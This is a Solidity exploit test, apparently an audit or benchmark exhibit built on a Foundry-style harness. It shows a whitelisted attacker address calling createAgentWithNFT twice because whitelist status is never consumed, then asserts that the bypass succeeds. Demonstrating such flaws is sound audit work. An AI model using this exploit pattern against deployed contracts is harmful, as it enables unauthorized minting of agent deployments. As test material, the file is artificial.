// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xB0B);
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        // First agent creation via NFT path; whitelist status is not consumed.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "p1", address(0), "s1", 1);

        // Second agent creation by the same whitelisted attacker via NFT path.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)),
            "p2",
            address(0),
            "s2",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserRepeatsCreateAgentWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "token not pickup");
    }
}
